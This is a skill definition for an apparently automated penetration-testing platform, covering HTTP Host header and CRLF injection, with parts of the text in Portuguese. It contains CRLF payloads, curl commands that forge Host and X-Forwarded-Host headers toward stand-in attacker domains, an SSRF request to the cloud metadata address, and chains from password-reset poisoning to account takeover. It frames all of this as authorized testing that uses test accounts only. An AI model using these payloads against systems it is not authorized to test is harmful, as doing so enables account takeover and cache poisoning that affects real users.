---
skill_id: skill.family.header_injection
name: HTTP Header / Host Injection (CRLF)
version: 1.1.0
category: vulnerability_testing
family_id: header_injection
phase_ids:
- P04
- P05
- P06
- P10
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-crlf
optional_tools:
- curl-headers
- nuclei-headers
- nuclei
fallback_tools:
- curl-headers
- nuclei-headers
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.host_header_injection
aliases:
- host header injection
- header injection
- http response splitting
- crlf injection
- host header poisoning
- cache poisoning header
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica header_injection (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

HTTP Header / Host Injection (CRLF) — Entrada injeta CR/LF em cabeçalhos de resposta ou Host altera conteúdo/link gerado.

Família canônica `header_injection` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.host_header_injection`.

# When To Use

- Fase(s) primária(s): P10
- Fases relacionadas: P04, P05, P06, P10
- Gatilhos/aliases: host header injection, header injection, http response splitting, crlf injection, host header poisoning, cache poisoning header

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-crlf`

# Execution Strategy

1. Host header poisoning: trocar Host e verificar se link de reset/redirect usa o Host forjado
2. X-Forwarded-Host: mesma checagem quando a borda propaga o header

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-crlf | templates CRLF | stage 1 |
| curl-headers | confirmação manual com canário | stage 2 |

# Payload Candidates

- `%0d%0aX-Canary:%20injected`
- `%0d%0aSet-Cookie:%20canary=1`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: header canário presente na resposta
- strong: link gerado com host forjado
- weak: reflexão de input no corpo sem quebra de header

Política de evidência: header_injection: reflexão no corpo ≠ injeção de header

# Validation Logic

- **Sinal de confirmação**: Entrada injeta CR/LF em cabeçalhos de resposta ou Host altera conteúdo/link gerado.
- **Método seguro**: Injetar %0d%0a com header canário e confirmar header novo na resposta.
- **Ferramentas de confirmação**: `nuclei-crlf`, `curl-headers`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.header_injection": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "header_injection"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.host_header_injection) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.host_header_injection — Host Header Injection Risk Validation

> Fonte: `skills/vulnerability_testing/host_header_injection.md` (superseded_by skill.family.header_injection)

### Objective

Validate Host Header Injection risk where the application uses the HTTP `Host` header (or `X-Forwarded-Host`, `X-Host`) to construct URLs in responses, password reset emails, redirects, or CDN requests. Attacker-controlled host values can redirect password reset links to attacker-controlled infrastructure, poison the web cache, or trigger SSRF.

### When To Use

Use when reports or memory mention:
- Password reset link using the `Host` header to construct the reset URL
- Web cache poisoning via Host or X-Forwarded-Host header
- SSRF via `Host` header when used in server-side requests
- `X-Forwarded-Host` reflected in response (CDN proxy abuse)
- `Absolute-URI` in HTTP/1.1 request processed by back-end
- Application reflects `Host` header in response (CSRF, open redirect, XSS vectors)

### Preconditions

- Endpoint in scope processes or reflects the `Host` header.
- No real user email addresses are used — only test account owned by tester.
- External canary domain approved for validation.
- Password reset testing uses only authorized test accounts.

### Offensive Reasoning

- O que essa descoberta pode permitir? Redirect sensitive links (password reset) to attacker-controlled servers; poison CDN cache with arbitrary content.
- Isso pode gerar pivo? Yes, password reset link poisoning → ATO; cache poisoning → stored XSS for all users.
- Isso pode expor credenciais? Yes, password reset token captured by attacker → full account takeover.
- Isso pode aumentar superficie? Yes, reveals which application flows trust the Host header.
- Isso pode virar attack path? Yes, Host injection → ATO is one of the most common HackerOne critical findings.

Common HackerOne patterns (TOPACCOUNTTAKEOVER + TOP100UPVOTED):
- **Password reset link poisoning**: App sends email with `https://TARGET.COM/reset?token=X`. If `TARGET.COM` comes from the `Host` header, attacker sends `Host: attacker.com` → email contains `https://attacker.com/reset?token=X` → attacker captures token.
- **X-Forwarded-Host poisoning**: App behind CDN uses `X-Forwarded-Host` for URL construction. Attacker injects `X-Forwarded-Host: attacker.com` → app generates links pointing to attacker's domain.
- **Web cache poisoning via Host**: CDN caches the response for the canonical URL; if the cached response was generated with `Host: attacker.com` in it → all users receive attacker's hostname.
- **SSRF via absolute URI**: `GET http://169.254.169.254/latest/meta-data/ HTTP/1.1` — if app constructs server-side requests using Host header.
- **Host header CSRF**: App generates CSRF token URLs based on Host → attacker controls CSRF token delivery.

### Execution Strategy

**HOW to detect Host header reflection:**
```bash
CANARY="attacker-canary-1337.example.com"

### Test 1: Basic Host header injection
curl -s "https://target.com/" \
  -H "Host: $CANARY" \
  | grep -i "$CANARY"
### If canary appears in response body: Host is reflected

### Test 2: X-Forwarded-Host injection (for CDN/proxy-backed apps)
curl -s "https://target.com/" \
  -H "X-Forwarded-Host: $CANARY" \
  | grep -i "$CANARY"

### Test 3: X-Host header
curl -s "https://target.com/" \
  -H "X-Host: $CANARY" \
  | grep -i "$CANARY"

### Test 4: Absolute-URI request
curl -s "http://target.com/" \
  --request-target "http://$CANARY/" \
  | grep -i "$CANARY"
```

**HOW to test password reset link poisoning:**
```bash
### IMPORTANT: Only use a test account you own. Never test with real users.
### This test sends a password reset email to the test account's email

CANARY_HOST="attacker-test-1337.example.com"

### Send reset request with poisoned Host header
curl -s -X POST "https://target.com/auth/forgot-password" \
  -H "Host: $CANARY_HOST" \
  -H "Content-Type: application/json" \
  -d '{"email": "YOUR_TEST_ACCOUNT@yourdomain.com"}' \
  -w "\n--- STATUS: %{http_code} ---\n" \
  | tee password_reset_host_test.txt

### Evidence: Check the reset email received at YOUR_TEST_ACCOUNT@yourdomain.com
### If the reset link contains "attacker-test-1337.example.com": HOST INJECTION CONFIRMED
### The token would be sent to a domain the attacker controls → account takeover

### Also test X-Forwarded-Host
curl -s -X POST "https://target.com/auth/forgot-password" \
  -H "X-Forwarded-Host: $CANARY_HOST" \
  -H "Content-Type: application/json" \
  -d '{"email": "YOUR_TEST_ACCOUNT@yourdomain.com"}' \
  -w "\n--- STATUS: %{http_code} ---\n"
```

**HOW to test web cache poisoning via Host:**
```bash
CANARY_HOST="cache-poison-test-1337.example.com"

### Send request with canary Host to seed the cache
curl -s "https://target.com/page" \
  -H "X-Forwarded-Host: $CANARY_HOST" \
  | grep -i "$CANARY_HOST"

### Check if response is cached with canary value
curl -sI "https://target.com/page" | grep -iE "age:|x-cache"
### If Age: >0 and body contains canary: cache poisoning confirmed
```

**HOW to detect Host header reflection in specific contexts:**
```bash
### Check where the canary Host appears in the response
curl -s "https://target.com/page" \
  -H "X-Forwarded-Host: canary.example.com" \
  | grep -iE "canary|href|src|action|location|url"
### High-value sinks where Host appears:
### href="https://canary.example.com/..."  → link poisoning
### <script src="https://canary.example.com/js/..."> → script src hijack
### Location: https://canary.example.com  → redirect poisoning
### action="https://canary.example.com/form" → form action hijack
```

**Negative control (same request with legitimate Host):**
```bash
### Confirm baseline — legitimate Host doesn't cause any issue
curl -s "https://target.com/page" \
  -H "Host: target.com" \
  | grep -i "canary"  # Should NOT appear
```

### Tool Mapping

- curl-headers: Host/X-Forwarded-Host header injection and response capture.
- curl: body reflection check when sensitive URLs are in response.
- nuclei: optional host header injection templates.
- manual_http_probe: fallback for browser-based flows (password reset email check).

### Payload Candidates

Host header canary values:
```
Host: attacker-canary.example.com
X-Forwarded-Host: attacker-canary.example.com
X-Host: attacker-canary.example.com
X-Original-Host: attacker-canary.example.com
Forwarded: host=attacker-canary.example.com
```

Port-based bypass (some apps only check domain, not port):
```
Host: target.com:attacker.com
Host: target.com@attacker.com
```

Absolute URI:
```
GET http://attacker.com/ HTTP/1.1
Host: target.com
```

### MCP Execution Requirements

Compile a Tool Plan for `curl-headers` via MCP. Evidence must include: header injected, response showing canary reflection location, and confirmation that no real user email was used.

### Expected Evidence

For each host header test:

- `header_injected`: exact header and canary value used (`X-Forwarded-Host: canary-1337.example.com`).
- `response_showing_reflection`: response body/headers containing the canary value.
- `reflection_context`: where the canary appears (password reset URL, script src, href, Location header, form action).
- `sensitive_context_classification`: password reset / web cache / SSRF / script injection.
- `negative_control`: same request with legitimate Host — canary does NOT appear.
- `email_evidence`: for password reset tests — confirmation the email contained the canary domain (screenshot or email body, redacted).
- `account_confirmation`: statement that only test accounts were used, no real user data involved.

**HOW to confirm severity:**
- **Critical**: Canary appears in password reset email link → attacker can capture reset tokens.
- **High**: Canary in `<script src=...>` → script injection; in redirect → open redirect chain.
- **Medium**: Canary in non-sensitive response (footer links, canonical URLs).
- **Informational**: X-Forwarded-Host reflected in response but no security-sensitive context.

### Validation Logic

**HOW to validate — step by step:**

1. **Inject canary Host header**: `X-Forwarded-Host: canary.example.com`.
2. **Check response body**: Does the canary appear in any URL-constructing context?
3. **For password reset**: Send reset with canary host; check the received email for canary domain in reset link.
4. **For cache poisoning**: Check if response gets cached with canary value (Age: >0 on follow-up).
5. **Run negative control**: Legitimate Host value — canary must not appear.

Status decisions:
- `validated`: Canary appears in password reset email link OR script src / href in cached response OR server-side redirect uses canary host. Context must be security-sensitive.
- `partial`: Canary reflected in response body but not in a security-sensitive context (e.g., only in a comment or non-functional URL).
- `inconclusive`: App ignores Host/X-Forwarded-Host; canary never reflected.
- `blocked`: Password reset testing requires email access not available; cache test would affect real users.

### Retry Strategy

If `Host` is rejected (400 Bad Request), try:
- `X-Forwarded-Host` instead.
- `X-Original-Host`.
- `Forwarded: host=canary.example.com`.
- Absolute-URI format for HTTP/1.1 requests.

### Chaining Opportunities

- Host injection + password reset → account takeover (most critical chain).
- Host injection + web cache → cache poisoning → stored XSS for all users.
- Host injection + script src → malicious JS loaded by all users.
- Host injection + OAuth redirect_uri → auth code theft.
- X-Forwarded-Host + SSRF → internal network probing via header.

### False Positive Controls

- Confirm canary appears in the actual response (not just a generic test hit).
- Confirm the reflected context is security-sensitive (not just a log or debug output).
- For cache poisoning: confirm the cache serves the response to unauthenticated users.
- Ensure the email received contains the canary domain (not just any email).

### Post-Execution Updates

Update host-injection memory, attack path candidates, password reset risk flag and human review queue.

#### Changelog

##### 1.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: initial_skill
- Added learning: Password reset link poisoning via Host header, X-Forwarded-Host cache poisoning, absolute-URI injection, script src hijack patterns from TOP100UPVOTED and TOPACCOUNTTAKEOVER.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
